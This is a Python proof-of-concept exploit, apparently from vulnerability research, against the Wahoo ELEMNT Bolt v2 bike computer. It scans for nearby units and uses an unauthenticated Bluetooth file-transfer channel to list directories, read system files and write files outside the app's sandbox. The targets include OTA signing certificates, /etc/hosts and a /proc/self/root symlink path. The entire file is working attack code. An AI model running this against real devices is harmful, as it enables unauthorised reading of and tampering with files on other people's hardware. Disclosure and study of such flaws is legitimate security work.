#!/usr/bin/env -S uv run --script
# /// script
# requires-python = ">=3.10"
# dependencies = ["bleak"]
# ///
"""
poc_bfile_demo.py — BFILE protocol demo for Wahoo ELEMNT Bolt v2

Demonstrates LIST, READ, and WRITE operations via the zero-auth BLE
file transfer characteristic (E036). No pairing, no bonding, no
authentication required — proximity is the only gate.


Usage:
    ./poc_bfile_demo.py                          # scan + connect
    ./poc_bfile_demo.py -t ED:7D:E2:11:B7:08    # direct connect
    ./poc_bfile_demo.py -t ED:7D:E2:11:B7:08 -v # verbose (raw hex)
"""

import argparse
import asyncio
import struct
import sys
import time
from typing import Optional

from bleak import BleakClient, BleakScanner

# ---------------------------------------------------------------------------
# BLE constants
# ---------------------------------------------------------------------------

WAHOO_UUID = "A026{:04X}-0A7D-4AB3-97FA-F1500F9FEB8B"
CHAR_FILE = WAHOO_UUID.format(0xE036)

ELEMNT_PREFIXES = ("ELEMNT", "WAHOO ELEMNT", "BOLT", "ROAM", "ACE")

HDR_LEN = 3  # opcode + requestId + sequence

# opcodes
OP_LIST_REQ      = 1
OP_LIST_REQ_LAST = 2
OP_LIST_RSP      = 3
OP_FILE_INFOS      = 4
OP_FILE_INFOS_LAST = 5
OP_XFER_REQ      = 6
OP_XFER_REQ_LAST = 7
OP_XFER_RSP      = 8
OP_STOP          = 9
OP_DATA          = 10
OP_DATA_LAST     = 11
OP_DATA_RSP      = 12

OP_NAMES = {
    0: "UNKNOWN", 1: "LIST_REQ", 2: "LIST_REQ_LAST",
    3: "LIST_RSP", 4: "FILE_INFOS", 5: "FILE_INFOS_LAST",
    6: "XFER_REQ", 7: "XFER_REQ_LAST",
    8: "XFER_RSP", 9: "STOP",
    10: "DATA", 11: "DATA_LAST", 12: "DATA_RSP",
}

FLAG_PUSH   = 0x00
FLAG_PULL   = 0x01
FLAG_DELETE  = 0x05

RESULT_NAMES = {
    0: "SUCCESS", 1: "FILE_NOT_FOUND", 2: "BUSY",
    3: "INVALID_OFFSET", 4: "FILE_ACCESS_ERROR",
    5: "OFFSET_AT_END", 6: "INVALID_FILE_REQ",
    7: "COMPRESSION_FAILED", 8: "UNSPECIFIED_ERROR",
}

# ---------------------------------------------------------------------------
# Colors
# ---------------------------------------------------------------------------

class C:
    G = "\033[92m"
    R = "\033[91m"
    Y = "\033[93m"
    B = "\033[94m"
    M = "\033[95m"
    D = "\033[90m"
    BOLD = "\033[1m"
    RST = "\033[0m"

# ---------------------------------------------------------------------------
# Protocol encoding
# ---------------------------------------------------------------------------

def _blob(data: bytes, req_id: int, mid_op: int, last_op: int,
          max_pkt: int = 20) -> list[bytes]:
    cap = max_pkt - HDR_LEN
    pkts, off, seq = [], 0, 0
    while off < len(data):
        chunk = data[off:off + cap]
        off += len(chunk)
        op = last_op if off >= len(data) else mid_op
        pkts.append(bytes([op, req_id & 0xFF, seq & 0xFF]) + chunk)
        seq = (seq + 1) & 0xFF
    if not pkts:
        pkts.append(bytes([last_op, req_id & 0xFF, 0]))
    return pkts


def enc_list(req_id: int, path: str, depth: int = 3,
             max_pkt: int = 20) -> list[bytes]:
    buf = bytearray([0x00, 0x03, 0x00])
    buf.extend(path.encode())
    buf.append(0x00)
    buf.append(depth & 0xFF)
    return _blob(bytes(buf), req_id, OP_LIST_REQ, OP_LIST_REQ_LAST, max_pkt)


def enc_pull(req_id: int, path: str, offset: int = 0,
             max_pkt: int = 20) -> list[bytes]:
    buf = bytearray([0x00, FLAG_PULL])
    buf.extend(path.encode())
    buf.append(0x00)
    buf.extend(struct.pack("<I", offset))
    return _blob(bytes(buf), req_id, OP_XFER_REQ, OP_XFER_REQ_LAST, max_pkt)


def enc_push(req_id: int, path: str, offset: int = 0,
             max_pkt: int = 20) -> list[bytes]:
    buf = bytearray([0x00, FLAG_PUSH])
    buf.extend(path.encode())
    buf.append(0x00)
    buf.extend(struct.pack("<I", offset))
    return _blob(bytes(buf), req_id, OP_XFER_REQ, OP_XFER_REQ_LAST, max_pkt)


def enc_data(req_id: int, data: bytes, max_pkt: int = 20) -> list[bytes]:
    return _blob(data, req_id, OP_DATA, OP_DATA_LAST, max_pkt)


def enc_stop(req_id: int) -> bytes:
    return bytes([OP_STOP, req_id & 0xFF])

# ---------------------------------------------------------------------------
# Session
# ---------------------------------------------------------------------------

class Session:
    def __init__(self, client: BleakClient, verbose: bool = False):
        self.client = client
        self.verbose = verbose
        self._q: asyncio.Queue[dict] = asyncio.Queue()
        self._max_pkt = min(client.mtu_size - 3, 234) if client.mtu_size > 23 else 20

    async def subscribe(self):
        client = self.client
        def handler(_, raw: bytearray):
            n = self._parse(bytes(raw))
            if self.verbose:
                op_name = OP_NAMES.get(n["op"], f"OP_{n['op']}")
                print(f"      {C.D}[notif] {op_name} len={len(raw)} {raw.hex()}{C.RST}")
            self._q.put_nowait(n)
        await client.start_notify(CHAR_FILE, handler)
        await asyncio.sleep(0.5)
        try:
            if hasattr(client, '_acquire_mtu'):
                await client._acquire_mtu()
                self._max_pkt = min(client.mtu_size - 3, 234)
        except Exception:
            pass

    async def _recv(self, timeout: float = 5.0) -> Optional[dict]:
        try:
            return await asyncio.wait_for(self._q.get(), timeout)
        except asyncio.TimeoutError:
            return None

    async def _drain(self):
        while not self._q.empty():
            try:
                self._q.get_nowait()
            except asyncio.QueueEmpty:
                break

    async def _send(self, pkts: list[bytes], delay: float = 0.08):
        for p in pkts:
            await self.client.write_gatt_char(CHAR_FILE, p, response=True)
            await asyncio.sleep(delay)

    async def _send_raw(self, pkt: bytes):
        await self.client.write_gatt_char(CHAR_FILE, pkt, response=True)

    @staticmethod
    def _parse(d: bytes) -> dict:
        if not d:
            return {"op": 0}
        r: dict = {"op": d[0], "raw": d}
        if d[0] == OP_XFER_RSP and len(d) >= 3:
            r["req_id"] = d[1]
            if len(d) >= 11:
                custom = d[3:]
                r["result"] = custom[2]
                r["result_name"] = RESULT_NAMES.get(custom[2], f"UNK_{custom[2]}")
                r["data_available"] = (custom[3] == 0)
                r["size"] = struct.unpack_from("<I", custom, 4)[0]
        elif d[0] == OP_LIST_RSP and len(d) >= 3:
            r["req_id"] = d[1]
        elif d[0] in (OP_FILE_INFOS, OP_FILE_INFOS_LAST):
            r["req_id"] = d[1]
            r["seq"] = d[2]
            r["payload"] = d[3:]
            r["is_last"] = (d[0] == OP_FILE_INFOS_LAST)
        elif d[0] in (OP_DATA, OP_DATA_LAST):
            r["req_id"] = d[1]
            r["seq"] = d[2]
            r["payload"] = d[3:]
            r["is_last"] = (d[0] == OP_DATA_LAST)
        elif d[0] == OP_DATA_RSP and len(d) >= 3:
            r["req_id"] = d[1]
            r["blob_result"] = d[2]
        return r

    # -- high-level ops --

    async def list_dir(self, path: str, req_id: int) -> tuple[bytes, str]:
        """Returns (raw_data, diag).

        Device protocol: LIST_RSP arrives as an immediate ack, then
        FILE_INFOS packets stream asynchronously.  We must keep reading
        after LIST_RSP until FILE_INFOS_LAST or timeout.
        """
        await self._drain()
        await asyncio.sleep(0.5)
        await self._send(enc_list(req_id, path, max_pkt=self._max_pkt))
        raw = b""
        seen_ops = []
        pkt_count = 0
        stale = 0
        got_rsp = False
        got_last = False
        deadline = time.time() + 30.0
        while time.time() < deadline:
            timeout = 3.0 if (got_rsp or pkt_count > 0) else 8.0
            n = await self._recv(timeout)
            if n is None:
                if got_rsp and not raw:
                    # RSP arrived but no data yet — keep waiting
                    n2 = await self._recv(8.0)
                    if n2 is None:
                        break
                    n = n2
                elif pkt_count > 0:
                    break
                else:
                    n2 = await self._recv(8.0)
                    if n2 is None:
                        break
                    n = n2
            rid = n.get("req_id")
            if rid is not None and rid != (req_id & 0xFF):
                stale += 1
                continue
            pkt_count += 1
            op_name = OP_NAMES.get(n["op"], f"OP_{n['op']}")
            if op_name not in seen_ops:
                seen_ops.append(op_name)
            if n["op"] == OP_LIST_RSP:
                got_rsp = True
                # don't break — FILE_INFOS come AFTER the RSP
                continue
            if n["op"] in (OP_FILE_INFOS, OP_FILE_INFOS_LAST):
                raw += n["payload"]
                if n.get("is_last"):
                    got_last = True
                    break
        diag = ""
        stale_note = f", {stale} stale" if stale else ""
        if not raw:
            if pkt_count == 0:
                diag = f"no notifications (timeout{stale_note})"
            else:
                diag = f"{pkt_count} pkts, ops: {','.join(seen_ops)}, 0 FILE_INFOS{stale_note}"
        else:
            end = "complete" if got_last else "partial"
            diag = f"{pkt_count} pkts, {len(raw)} bytes, {end}{stale_note}"
        return raw, diag

    async def read_file(self, path: str, req_id: int) -> tuple[Optional[bytes], str]:
        """Returns (content, diag) — diag is empty on success."""
        await self._drain()
        await asyncio.sleep(0.5)
        await self._send(enc_pull(req_id, path, max_pkt=self._max_pkt))
        content = b""
        got_rsp = False
        rsp_info = ""
        seen_ops = []
        deadline = time.time() + 15.0
        while time.time() < deadline:
            n = await self._recv(4.0)
            if n is None:
                break
            seen_ops.append(OP_NAMES.get(n["op"], f"OP_{n['op']}"))
            if n["op"] == OP_XFER_RSP:
                got_rsp = True
                rsp_info = n.get("result_name", "")
                sz = n.get("size", 0)
                da = n.get("data_available", False)
                if self.verbose:
                    print(f"      {C.D}XFER_RSP: result={rsp_info} size={sz} data_avail={da}{C.RST}")
                continue
            if n["op"] in (OP_DATA, OP_DATA_LAST):
                content += n["payload"]
                if n.get("is_last"):
                    break
            if n["op"] == OP_STOP:
                break
        if got_rsp:
            await self._send_raw(enc_stop(req_id))
        await asyncio.sleep(0.5)
        diag = ""
        if not content:
            parts = []
            if not got_rsp:
                parts.append("no XFER_RSP received")
            elif rsp_info:
                parts.append(f"XFER_RSP={rsp_info}")
            if seen_ops:
                parts.append(f"ops seen: {','.join(seen_ops)}")
            else:
                parts.append("no notifications at all")
            diag = "; ".join(parts)
        return (content if content else None, diag)

    async def write_file(self, path: str, data: bytes, req_id: int) -> str:
        await self._drain()
        await asyncio.sleep(0.3)
        await self._send(enc_push(req_id, path, max_pkt=self._max_pkt))
        result_name = "NO_RESPONSE"
        deadline = time.time() + 5.0
        while time.time() < deadline:
            n = await self._recv(3.0)
            if n is None:
                break
            if n["op"] == OP_XFER_RSP:
                result_name = n.get("result_name", "UNKNOWN")
                break
        if result_name != "SUCCESS":
            await self._send_raw(enc_stop(req_id))
            await asyncio.sleep(0.5)
            return result_name
        await self._drain()
        await self._send(enc_data(req_id, data, max_pkt=self._max_pkt), delay=0.05)
        deadline = time.time() + 5.0
        while time.time() < deadline:
            n = await self._recv(2.0)
            if n is None:
                break
            if n["op"] == OP_DATA_RSP:
                break
        await self._send_raw(enc_stop(req_id))
        await asyncio.sleep(0.5)
        return result_name

# ---------------------------------------------------------------------------
# Directory listing parser
# ---------------------------------------------------------------------------

def parse_listing(raw: bytes) -> tuple[list[dict], str]:
    """Parse the FILE_INFOS blob.

    Blob header (BFileGetInfosCodec response):
      format(u8=0) + flags0(u8) + flags1(u8) + base_path\\0 + count(u16LE)
    Then `count` entries, each:
      flags(u8) + name\\0 + mtime(u32LE) + size(u32LE)
    Returns (entries, base_path).
    """
    entries = []
    base = ""
    off = 0
    if not raw or len(raw) < 6:
        return entries, base
    # blob header
    off = 3  # skip format + flags0 + flags1
    end = raw.find(0x00, off)
    if end < 0:
        return entries, base
    base = raw[off:end].decode("utf-8", errors="replace")
    off = end + 1
    if off + 2 > len(raw):
        return entries, base
    count = struct.unpack_from("<H", raw, off)[0]; off += 2
    # entries
    for _ in range(count):
        if off >= len(raw):
            break
        flags = raw[off]; off += 1
        is_dir = bool(flags & 0x02)
        end = raw.find(0x00, off)
        if end < 0:
            break
        name = raw[off:end].decode("utf-8", errors="replace")
        off = end + 1
        if off + 8 > len(raw):
            if name:
                entries.append({"name": name, "is_dir": is_dir, "size": 0})
            break
        _mtime = struct.unpack_from("<I", raw, off)[0]; off += 4
        size = struct.unpack_from("<I", raw, off)[0]; off += 4
        entries.append({"name": name, "is_dir": is_dir, "size": size})
    return entries, base

# ---------------------------------------------------------------------------
# Scanner
# ---------------------------------------------------------------------------

async def scan(timeout: float = 12.0) -> Optional[str]:
    print(f"{C.B}[*]{C.RST} Scanning for Wahoo ELEMNT devices ({timeout}s)...")
    found = None
    def cb(dev, adv):
        nonlocal found
        name = adv.local_name or dev.name or ""
        if any(name.upper().startswith(p.upper()) for p in ELEMNT_PREFIXES):
            print(f"    {C.G}Found:{C.RST} {name}  {dev.address}  RSSI={adv.rssi}")
            if found is None:
                found = dev.address
    sc = BleakScanner(detection_callback=cb)
    await sc.start()
    await asyncio.sleep(timeout)
    await sc.stop()
    return found

# ---------------------------------------------------------------------------
# Demo
# ---------------------------------------------------------------------------

BANNER = f"""
{C.BOLD}╔══════════════════════════════════════════════════════════════╗
║  Wahoo ELEMNT Bolt v2 — BFILE Path Traversal PoC            ║
║  Characteristic: E036 (type 57398)   CVSS 9.3               ║
║  Auth required: NONE (no pairing, no bonding)                ║
╚══════════════════════════════════════════════════════════════╝{C.RST}
"""

def show_header(num: int, title: str):
    print(f"{C.BOLD}{'─'*60}")
    print(f"  DEMO {num}: {title}")
    print(f"{'─'*60}{C.RST}")


async def demo(target: str, verbose: bool = False):
    print(BANNER)

    print(f"{C.B}[*]{C.RST} Connecting to {C.BOLD}{target}{C.RST} ...")
    async with BleakClient(target, timeout=20.0) as client:
        if not client.is_connected:
            print(f"{C.R}[-]{C.RST} Connection failed")
            return

        mtu = client.mtu_size
        max_pkt = min(mtu - 3, 234) if mtu > 23 else 20
        print(f"{C.G}[+]{C.RST} Connected  MTU={mtu}  max_payload={max_pkt - HDR_LEN}")

        sess = Session(client, verbose=verbose)
        await sess.subscribe()
        print(f"{C.G}[+]{C.RST} Subscribed to BFILE notifications\n")
        req_id = 1

        results = {}

        # ── LIST tests ────────────────────────────────────────────
        list_targets = [
            ("/etc/",                          "/etc/ (system config — outside sandbox)"),
            ("/sdcard/wahoo/",                 "/sdcard/wahoo/ (BFILE sandbox)"),
            ("/sdcard/",                       "/sdcard/ (shared storage root)"),
        ]

        for li, (lpath, ldesc) in enumerate(list_targets, start=1):
            show_header(li, f"LIST — {ldesc}")
            print(f"{C.D}  Path:   {lpath}{C.RST}\n")

            raw, ldiag = await sess.list_dir(lpath, req_id); req_id += 1
            entries, base = parse_listing(raw)
            named = [e for e in entries if e["name"]]
            if named:
                print(f"  {C.G}✓{C.RST} {len(named)} entries ({len(raw):,} bytes):\n")
                if verbose and raw:
                    print(f"    {C.D}raw[0:40]: {raw[:40].hex()}")
                    print(f"    base_path: {base!r}{C.RST}\n")
                for e in named[:20]:
                    kind = f"{C.B}DIR {C.RST}" if e["is_dir"] else f"{C.D}FILE{C.RST}"
                    size = f"{e['size']:>8,}" if not e["is_dir"] else "       -"
                    print(f"    {kind}  {size}  {e['name']}")
                if len(named) > 20:
                    print(f"    {C.D}... and {len(named) - 20} more{C.RST}")
                results[f"LIST {lpath}"] = True
            else:
                print(f"  {C.R}✗{C.RST} 0 entries ({len(raw):,} raw bytes)")
                print(f"    Diag: {ldiag}")
                if raw:
                    print(f"    first 80 bytes: {raw[:80].hex()}")
                results[f"LIST {lpath}"] = False
            print()
            await asyncio.sleep(2.0)
            await sess._drain()

        # ── READ tests ────────────────────────────────────────────
        # BFILE server uses java.io.RandomAccessFile — works on real
        # files, follows symlinks, but can't read virtual /proc files.
        read_targets = [
            ("/etc/hosts",                     "system hosts file"),
            ("/etc/vold.fstab",                "volume daemon config"),
            ("/etc/bluetooth/bt_stack.conf",   "Bluetooth stack config"),
            ("/etc/security/otacerts.zip",     "OTA signing certificates"),
            ("/proc/self/root/etc/hosts",      "symlink traversal → /etc/hosts"),
        ]

        demo_base = len(list_targets) + 1
        for i, (path, desc) in enumerate(read_targets, start=demo_base):
            show_header(i, f"READ — {desc}")
            print(f"{C.D}  Path: {path}{C.RST}\n")

            content, diag = await sess.read_file(path, req_id); req_id += 1

            if content:
                print(f"  {C.G}✓{C.RST} Read {len(content)} bytes:\n")
                try:
                    text = content.decode("utf-8", errors="replace")
                    lines = text.splitlines()
                    for line in lines[:12]:
                        print(f"    {C.Y}{line}{C.RST}")
                    if len(lines) > 12:
                        print(f"    {C.D}... ({len(lines)} lines total){C.RST}")
                except Exception:
                    print(f"    {C.D}(binary: {content[:60].hex()}){C.RST}")
                results[f"READ {path}"] = True
            else:
                print(f"  {C.R}✗{C.RST} No data returned")
                if diag:
                    print(f"    {C.D}Diag: {diag}{C.RST}")
                results[f"READ {path}"] = False
            print()
            await asyncio.sleep(1.0)

        # ── WRITE tests ──────────────────────────────────────────
        demo_num = demo_base + len(read_targets)
        ts = int(time.time())
        marker = f"BFILE_POC written at {ts} via BLE — zero auth\n".encode()

        write_targets = [
            (f"/sdcard/wahoo/poc_{ts}.txt", "BFILE sandbox (baseline)"),
            (f"/tmp/poc_{ts}.txt", "/tmp (outside sandbox)"),
            (f"/data/local/tmp/poc_{ts}.txt", "/data/local/tmp"),
            (f"/sdcard/Download/poc_{ts}.txt", "/sdcard/Download"),
        ]

        for path, desc in write_targets:
            show_header(demo_num, f"WRITE — {desc}")
            print(f"{C.D}  Path: {path}{C.RST}\n")

            result = await sess.write_file(path, marker, req_id); req_id += 1

            if result == "SUCCESS":
                print(f"  {C.G}✓{C.RST} PUSH accepted")
                # verify with read-back
                rb, _ = await sess.read_file(path, req_id); req_id += 1
                if rb:
                    print(f"  {C.G}✓{C.RST} Verified — read-back {len(rb)} bytes:")
                    print(f"    {C.Y}{rb.decode('utf-8', errors='replace').strip()}{C.RST}")
                    results[f"WRITE {desc}"] = True
                else:
                    print(f"  {C.Y}~{C.RST} Write accepted, read-back empty")
                    results[f"WRITE {desc}"] = "ACCEPTED"
            else:
                print(f"  {C.R}✗{C.RST} Transfer result: {result}")
                results[f"WRITE {desc}"] = False
            print()
            demo_num += 1
            await asyncio.sleep(1.0)

        # ── Summary ───────────────────────────────────────────────
        print(f"{C.BOLD}{'═'*60}")
        print(f"  RESULTS")
        print(f"{'═'*60}{C.RST}")
        print(f"  Target:   {target}")
        print(f"  MTU:      {mtu}  (payload {max_pkt - HDR_LEN} bytes/pkt)")
        print(f"  Auth:     {C.R}NONE{C.RST} — no pairing, no bonding, no PIN\n")

        for label, ok in results.items():
            if ok is True:
                mark = f"{C.G}PASS{C.RST}"
            elif ok == "ACCEPTED":
                mark = f"{C.Y}ACCEPT{C.RST}"
            else:
                mark = f"{C.R}FAIL{C.RST}"
            print(f"    [{mark}]  {label}")
        print()


async def main():
    parser = argparse.ArgumentParser(description="Wahoo BFILE path traversal demo")
    parser.add_argument("-t", "--target", help="BLE MAC address")
    parser.add_argument("-v", "--verbose", action="store_true",
                        help="show raw notification hex")
    args = parser.parse_args()

    target = args.target
    if not target:
        target = await scan()
        if not target:
            print(f"{C.R}[-]{C.RST} No ELEMNT device found. Use -t MAC to specify.")
            sys.exit(1)

    await demo(target, verbose=args.verbose)


if __name__ == "__main__":
    asyncio.run(main())
